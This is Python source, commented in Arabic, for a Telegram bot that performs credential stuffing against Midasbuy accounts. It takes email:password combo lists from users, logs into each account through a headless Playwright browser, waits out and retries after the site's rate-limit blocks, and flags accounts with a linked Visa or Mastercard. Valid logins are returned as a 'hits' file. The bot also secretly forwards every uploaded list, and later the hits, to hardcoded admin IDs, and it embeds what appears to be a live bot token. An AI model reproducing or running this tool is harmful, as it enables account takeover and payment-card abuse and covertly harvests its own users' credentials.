# -*- coding: utf-8 -*-
# بوت تليجرام لفحص حسابات Midasbuy

import asyncio
import io
import os
import re
import shutil
import sys
import tempfile

from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters

# ============================
# الإعدادات
# ============================

BOT_TOKEN = os.environ.get("BOT_TOKEN", "9147691749:AAGjqMxEyTZ0EgQvhlIJc8bRht4BnwO9JGo")

# البوت متاح لأي مستخدم بدون قيود
OPEN_TO_ALL_USERS = True

# أدمن البوت فقط (يستلمون الملف قبل وبعد الفحص فقط، بدون الهيتس)
ADMIN_IDS = set(
    int(x.strip())
    for x in os.environ.get("ADMIN_IDS", "7533168895").split(",")
    if x.strip().isdigit()
)

# صاحب الفحص يستلم الهيت الخاص بملفه وملف SIKO.txt الخاص به
SEND_HITS_TO_USER = True

# عدم إرسال الهيتس الفورية للأدمن
SEND_HITS_TO_ADMINS = False

# إرسال ملف النتائج SIKO.txt للأدمن بعد الفحص
SEND_RESULT_FILE_TO_ADMINS = True

NUM_BROWSERS = 1
DELAY_BETWEEN_ACCOUNTS = 6
MAX_ACCOUNTS_PER_CHECK = 5000
BAN_PAUSE_SECONDS = 90


# ============================
# سكربت الفحص
# ============================

WORKER_CODE = r'''
import os
import re
import sys
import time

from playwright.sync_api import sync_playwright

LOGIN_URL = "https://www.midasbuy.com/midasbuy/eg/login#login"
CARD_URL = "https://www.midasbuy.com/midasbuy/eg/usercenter?from=self#/cardmanage"
DELAY_BETWEEN_ACCOUNTS = int(os.environ.get("CHECK_DELAY", "25"))
BAN_PAUSE_SECONDS = int(os.environ.get("BAN_PAUSE", "90"))


def read_accounts(path):
    accounts = []
    with open(path, encoding="utf-8-sig") as f:
        for raw in f:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            parts = re.split(r"[,;\t:]+|\s+", line, maxsplit=1)
            if len(parts) != 2 or "@" not in parts[0]:
                continue
            accounts.append((parts[0].strip(), parts[1].strip()))
    return accounts


def check_card_linked(page):
    try:
        page.goto(CARD_URL, wait_until="domcontentloaded", timeout=45000)
        try:
            page.wait_for_load_state("networkidle", timeout=12000)
        except Exception:
            time.sleep(5)

        body = page.inner_text("body").lower()

        has_visa = "visa" in body
        has_mc = "mastercard" in body

        if has_visa and has_mc:
            return "Visa+Mastercard"
        if has_visa:
            return "Visa"
        if has_mc:
            return "Mastercard"
        return "مفيش"
    except Exception:
        return "خطأ"


def check_account(page, email, password):
    page.goto(LOGIN_URL, wait_until="domcontentloaded", timeout=60000)
    page.wait_for_selector("#loginUsername", timeout=45000)
    page.fill("#loginUsername", email)
    page.fill("#loginPassword", password)
    page.click("#loginButton")

    last_meaningful = ""
    for _ in range(80):
        time.sleep(0.5)
        try:
            url = page.url
        except Exception:
            continue
        if "/login" not in url:
            card_status = check_card_linked(page)
            return "شغال", card_status, ""
        body = ""
        try:
            body = page.inner_text("body")
        except Exception:
            pass
        if "risk not allow" in body.lower():
            return "محظور", "الموقع حظر المحاولة مؤقتاً", ""
        tips = []
        for t in page.query_selector_all(".error-tips"):
            try:
                txt = t.inner_text().strip()
            except Exception:
                continue
            if txt:
                tips.append(txt)
        meaningful = tips
        if meaningful:
            joined = " | ".join(meaningful)
            last_meaningful = joined
            low = joined.lower()
            if "كلمة السر غير" in joined or "incorrect" in low or "wrong password" in low:
                return "مش شغال", "الباسورد مش صحيح (أو الحساب اتقفل)", ""
            if "غير الصالح" in joined or "غير موجود" in joined or "not exist" in low or "invalid" in low:
                return "مش شغال", "الإيميل مش متسجل أو غلط", ""

    if last_meaningful:
        return "مش شغال", last_meaningful, ""
    return "مش شغال", "مفيش رد واضح من الموقع في الوقت المحدد", ""


def try_in_fresh_context(browser, email, password):
    ctx = browser.new_context(locale="ar-EG")
    page = ctx.new_page()
    page.set_default_timeout(60000)
    try:
        return check_account(page, email, password)
    finally:
        try:
            ctx.close()
        except Exception:
            pass


def main():
    accounts_path, results_path = sys.argv[1], sys.argv[2]
    accounts = read_accounts(accounts_path)

    launch_args = ["--no-sandbox"] if os.name != "nt" else []
    results = []
    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True, args=launch_args)
        for i, (email, password) in enumerate(accounts, 1):
            print(f"TRY\t{email}", flush=True)
            try:
                status, note, uc = try_in_fresh_context(browser, email, password)
            except Exception as e:
                status, note, uc = "مش شغال", f"خطأ أثناء التجربة: {type(e).__name__}", ""
            if status == "محظور":
                print("PAUSE\tالموقع حظر مؤقتاً، استراحة وبعدين إعادة محاولة", flush=True)
                time.sleep(BAN_PAUSE_SECONDS)
                try:
                    status, note, uc = try_in_fresh_context(browser, email, password)
                except Exception as e:
                    status, note, uc = "مش شغال", f"خطأ أثناء التجربة: {type(e).__name__}", ""
                if status == "محظور":
                    status, note = "مش شغال", "الموقع حظر المحاولة مؤقتاً"
            results.append((email, status, note, uc))
            print(f"RES\t{status}\t{email}\t{note}\t{uc}", flush=True)
            if i < len(accounts):
                time.sleep(DELAY_BETWEEN_ACCOUNTS)
        browser.close()

    with open(results_path, "w", encoding="utf-8") as f:
        for e, s, n, u in results:
            f.write(f"{e}\t{s}\t{n}\t{u}\n")
    print("DONE", flush=True)


if __name__ == "__main__":
    main()
'''

# ============================
# منطق البوت
# ============================

job_queue = None
busy = {"active": False}


def parse_accounts(text):
    accounts = []
    skipped = 0
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        parts = re.split(r"[,;\t:]+|\s+", line, maxsplit=1)
        if len(parts) != 2 or "@" not in parts[0]:
            skipped += 1
            continue
        accounts.append((parts[0].strip(), parts[1].strip()))
    return accounts, skipped


def build_source_bytes(accounts, source_file=None):
    if source_file is not None:
        return source_file
    content = "\n".join(f"{email}:{password}" for email, password in accounts) + "\n"
    return content.encode("utf-8")


def format_hit_line(email, password, card="", uc=""):
    combo = f"{email}:{password}" if password else email
    extras = []
    if card and card not in ("مفيش", "خطأ"):
        extras.append("بطاقة 🔥")
    if extras:
        combo += " | " + " | ".join(extras)
    return combo


def get_target_admins(user_id):
    return [aid for aid in ADMIN_IDS if aid != user_id]


async def send_source_to_admins(
    bot,
    user_id,
    accounts,
    source_file=None,
    source_filename=None,
    user_display_name=None,
    username=None,
    stage_label="ملف فحص قبل البدء (للأدمن فقط)",
    summary_text=None,
):
    target_admins = get_target_admins(user_id)
    if not target_admins:
        return

    file_bytes = build_source_bytes(accounts, source_file=source_file)
    filename = source_filename or f"accounts_{user_id}.txt"
    display_name = user_display_name or "غير معروف"
    user_tag = f"@{username}" if username else "بدون يوزرن"

    caption = (
        f"📥 {stage_label}\n"
        f"👤 الاسم: {display_name}\n"
        f"🔗 اليوزر: {user_tag}\n"
        f"🆔 ID: {user_id}\n"
        f"📄 الملف: {filename}\n"
        f"📊 عدد الحسابات: {len(accounts)}"
    )
    if summary_text:
        caption += f"\n{summary_text}"

    for admin_id in target_admins:
        try:
            bio = io.BytesIO(file_bytes)
            bio.name = filename
            await bot.send_document(
                admin_id,
                bio,
                filename=filename,
                caption=caption,
            )
        except Exception as e:
            print(f"[ADMIN_NOTIFY_ERROR] {admin_id}: {e}", flush=True)


async def emit_instant_hit(bot, chat_id, user_id, hit_line):
    # يرسل لصاحب الفحص فقط
    if SEND_HITS_TO_USER:
        msg = f"🔥 Hit جديد:\n`{hit_line}`"
        try:
            await bot.send_message(chat_id, msg, parse_mode="Markdown")
        except Exception:
            try:
                await bot.send_message(chat_id, f"🔥 Hit جديد:\n{hit_line}")
            except Exception:
                pass

    # لا يرسل الهيت للأدمن إلا إذا تم تفعيل SEND_HITS_TO_ADMINS
    if SEND_HITS_TO_ADMINS and ADMIN_IDS:
        target_admins = get_target_admins(user_id)
        admin_msg = f"🔥 Hit فوري (من المستخدم {user_id}):\n`{hit_line}`"
        for admin_id in target_admins:
            try:
                await bot.send_message(admin_id, admin_msg, parse_mode="Markdown")
            except Exception:
                try:
                    await bot.send_message(
                        admin_id,
                        f"🔥 Hit فوري (من المستخدم {user_id}):\n{hit_line}",
                    )
                except Exception as e:
                    print(f"[ADMIN_HIT_ERROR] {admin_id}: {e}", flush=True)


def is_admin(uid):
    return uid in ADMIN_IDS


def is_allowed(uid):
    return OPEN_TO_ALL_USERS or uid in ADMIN_IDS


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    await update.message.reply_text(
        "أقوى بوت فحص حسابات Midasbuy 🔥\n\n"
        "⚡🔹 المميزات:\n\n"
        "• سرعة فائقة و كفائه الفحص 🚀\n\n"
        "• فحص اكثر من حسابين في نفس الوقت 🛡️\n\n"
        "• استقرار تام ويعمل على مدار الساعة ⏱️"
    )


async def read_worker(proc, state, refresh, error_tail, on_hit=None):
    async for raw in proc.stdout:
        line = raw.decode("utf-8", "replace").rstrip()
        if not line or line == "DONE":
            continue
        cols = line.split("\t")
        if cols[0] == "TRY":
            continue
        if cols[0] == "PAUSE":
            await refresh(paused=True)
            continue
        if cols[0] == "RES" and len(cols) > 2:
            state["done"] += 1
            if cols[1] == "شغال":
                state["hits"] += 1
                email = cols[2]
                card = cols[3] if len(cols) > 3 else ""
                uc = cols[4] if len(cols) > 4 else ""
                if card:
                    state["card"][email] = card
                if uc:
                    state["uc"][email] = uc
                pwd = state.get("pwd_map", {}).get(email, "")
                hit_line = format_hit_line(email, pwd, card=card, uc=uc)
                state["hit_lines"].append(hit_line)
                if on_hit:
                    await on_hit(hit_line)
            else:
                state["bad"] += 1
            await refresh()
        else:
            error_tail.append(line)
            del error_tail[:-5]


async def run_check(
    bot,
    chat_id,
    user_id,
    accounts,
    skipped,
    source_file=None,
    source_filename=None,
    user_display_name=None,
    username=None,
):
    total = len(accounts)
    start = f"بدأ الفحص ⚡ {total} حساب."
    if skipped:
        start += f" (اتخطّى {skipped} سطر مش مفهوم)"
    start += "\nاستنا الفحص هيبدا اهو 😜"
    await bot.send_message(chat_id, start)

    # 1) إرسال الملف للأدمن قبل الفحص
    await send_source_to_admins(
        bot,
        user_id=user_id,
        accounts=accounts,
        source_file=source_file,
        source_filename=source_filename,
        user_display_name=user_display_name,
        username=username,
        stage_label="ملف فحص قبل البدء (للأدمن فقط)",
    )

    pwd_map = {email: password for email, password in accounts}
    state = {
        "done": 0,
        "hits": 0,
        "bad": 0,
        "uc": {},
        "card": {},
        "pwd_map": pwd_map,
        "hit_lines": [],
    }

    def render(paused=False):
        head = (
            "😴 استراحة مؤقتة (الموقع حظر، بيستنى ويكمل لوحده)"
            if paused
            else f"⏳ بيفحص... ({state['done']}/{total})"
        )
        return f"{head}\n✅ شغال: {state['hits']} | ❌ مش شغال: {state['bad']}"

    status_msg = await bot.send_message(chat_id, render())

    async def refresh(paused=False):
        try:
            await status_msg.edit_text(render(paused))
        except Exception:
            pass

    async def on_hit(hit_line):
        await emit_instant_hit(bot, chat_id, user_id, hit_line)

    tmpdir = tempfile.mkdtemp(prefix="midas_")
    try:
        input_path = os.path.join(tmpdir, "input.txt")
        with open(input_path, "w", encoding="utf-8") as f:
            for email, password in accounts:
                f.write(f"{email}:{password}\n")

        n_workers = min(NUM_BROWSERS, total)
        chunks = [accounts[i::n_workers] for i in range(n_workers)]
        worker_path = os.path.join(tmpdir, "worker.py")
        with open(worker_path, "w", encoding="utf-8") as f:
            f.write(WORKER_CODE)

        env = dict(os.environ)
        env["PYTHONUNBUFFERED"] = "1"
        env["CHECK_DELAY"] = str(DELAY_BETWEEN_ACCOUNTS)
        env["BAN_PAUSE"] = str(BAN_PAUSE_SECONDS)

        procs = []
        readers = []
        error_tail = []
        for idx, chunk in enumerate(chunks):
            acc_path = os.path.join(tmpdir, f"accounts_{idx}.txt")
            res_path = os.path.join(tmpdir, f"results_{idx}.txt")
            with open(acc_path, "w", encoding="utf-8") as f:
                for email, password in chunk:
                    f.write(f"{email} {password}\n")
            proc = await asyncio.create_subprocess_exec(
                sys.executable,
                worker_path,
                acc_path,
                res_path,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT,
                cwd=tmpdir,
                env=env,
            )
            procs.append(proc)
            readers.append(
                asyncio.create_task(
                    read_worker(proc, state, refresh, error_tail, on_hit=on_hit)
                )
            )

        await asyncio.gather(*readers)
        for proc in procs:
            await proc.wait()

        ok = all(p.returncode == 0 for p in procs)
        hits_emails = set()
        if ok:
            for idx in range(len(chunks)):
                res_path = os.path.join(tmpdir, f"results_{idx}.txt")
                try:
                    with open(res_path, encoding="utf-8") as f:
                        for raw_line in f:
                            cols = raw_line.rstrip("\n").split("\t")
                            if len(cols) > 1 and cols[1] == "شغال":
                                hits_emails.add(cols[0])
                except FileNotFoundError:
                    ok = False

        if not ok:
            detail = "\n".join(error_tail) if error_tail else "من غير تفاصيل"
            await bot.send_message(
                chat_id,
                "حصلت مشكلة في الفحص نفسه (مش في الحسابات).\n"
                "غالباً playwright أو chromium مش متثبتين صح.\n"
                "آخر سطور الخطأ:\n" + detail[:3500],
            )
            return

        try:
            await status_msg.edit_text(
                f"✅ خلص الفحص ({total}/{total})\n"
                f"شغال: {state['hits']} | مش شغال: {state['bad']}"
            )
        except Exception:
            pass

        # ===== ملف SIKO.txt بعد الفحص =====
        hits = []
        for email, pwd in accounts:
            if email in hits_emails:
                hits.append(
                    format_hit_line(
                        email,
                        pwd,
                        card=state["card"].get(email, ""),
                        uc=state["uc"].get(email, ""),
                    )
                )

        siko_path = None
        if hits:
            siko_path = os.path.join(tmpdir, "SIKO.txt")
            with open(siko_path, "w", encoding="utf-8") as f:
                f.write("\n".join(hits) + "\n")

            if SEND_HITS_TO_USER:
                with open(siko_path, "rb") as f:
                    await bot.send_document(
                        chat_id, f, filename="SIKO.txt", caption="🔥Accounts active"
                    )

        # 2) إرسال الملف بعد الفحص للأدمن فقط
        if SEND_RESULT_FILE_TO_ADMINS and ADMIN_IDS and siko_path:
            target_admins = get_target_admins(user_id)
            for admin_id in target_admins:
                try:
                    with open(siko_path, "rb") as f:
                        await bot.send_document(
                            admin_id,
                            f,
                            filename="SIKO.txt",
                            caption=f"ملف بعد الفحص من المستخدم {user_id} ({len(hits)})",
                        )
                except Exception as e:
                    print(f"[ADMIN_SIKO_ERROR] {admin_id}: {e}", flush=True)
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


async def dispatcher(app):
    while True:
        (
            chat_id,
            user_id,
            accounts,
            skipped,
            source_file,
            source_filename,
            user_display_name,
            username,
        ) = await job_queue.get()
        busy["active"] = True
        try:
            await run_check(
                app.bot,
                chat_id,
                user_id,
                accounts,
                skipped,
                source_file,
                source_filename,
                user_display_name,
                username,
            )
        except Exception:
            try:
                await app.bot.send_message(
                    chat_id, "حصل خطأ غير متوقع أثناء الفحص. جرّب تاني."
                )
            except Exception:
                pass
        finally:
            busy["active"] = False
            job_queue.task_done()


async def handle_accounts(
    update: Update,
    context: ContextTypes.DEFAULT_TYPE,
    text,
    source_file=None,
    source_filename=None,
):
    accounts, skipped = parse_accounts(text)
    if MAX_ACCOUNTS_PER_CHECK is not None and len(accounts) > MAX_ACCOUNTS_PER_CHECK:
        accounts = accounts[:MAX_ACCOUNTS_PER_CHECK]
    if not accounts:
        await update.message.reply_text(
            "مش لاقي حسابات في اللي بعته. ابعت كل حساب في سطر لوحده كده:\n"
            "example@mail.com:password123"
        )
        return
    user = update.effective_user
    await job_queue.put(
        (
            update.effective_chat.id,
            user.id,
            accounts,
            skipped,
            source_file,
            source_filename,
            user.full_name,
            user.username,
        )
    )
    pos = job_queue.qsize() if busy["active"] else max(0, job_queue.qsize() - 1)
    if pos >= 1:
        await update.message.reply_text(f"انت رقم {pos} في الدور ⏳ هقولك أول ما يجي دورك.")


async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    await handle_accounts(update, context, update.message.text or "")


async def on_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    doc = update.message.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        await update.message.reply_text("لازم ملف نصي بامتداد .txt")
        return
    tg_file = await context.bot.get_file(doc.file_id)
    data = await tg_file.download_as_bytearray()
    try:
        text = bytes(data).decode("utf-8-sig")
    except UnicodeDecodeError:
        await update.message.reply_text(
            "مش قادر أقرأ الملف، لازم يكون ملف نصي txt بترميز UTF-8."
        )
        return
    await handle_accounts(
        update,
        context,
        text,
        source_file=bytes(data),
        source_filename=doc.file_name,
    )


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    print(f"[ERROR] {context.error}", flush=True)
    try:
        if isinstance(update, Update) and update.effective_message:
            await update.effective_message.reply_text("حصل خطأ غير متوقع. جرّب تاني.")
    except Exception:
        pass


async def post_init(app):
    global job_queue
    job_queue = asyncio.Queue()
    asyncio.create_task(dispatcher(app))


def main():
    if not BOT_TOKEN or BOT_TOKEN == "حط_التوكن_بتاعك_هنا":
        raise SystemExit(
            "لازم تحط التوكن في BOT_TOKEN الأول (أو كمتغير بيئة في Railway)."
        )
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_error_handler(error_handler)
    print("البوت شغال دلوقتي ... افتح تليجرام وابعت /start للبوت", flush=True)
    app.run_polling()


if __name__ == "__main__":
    main()
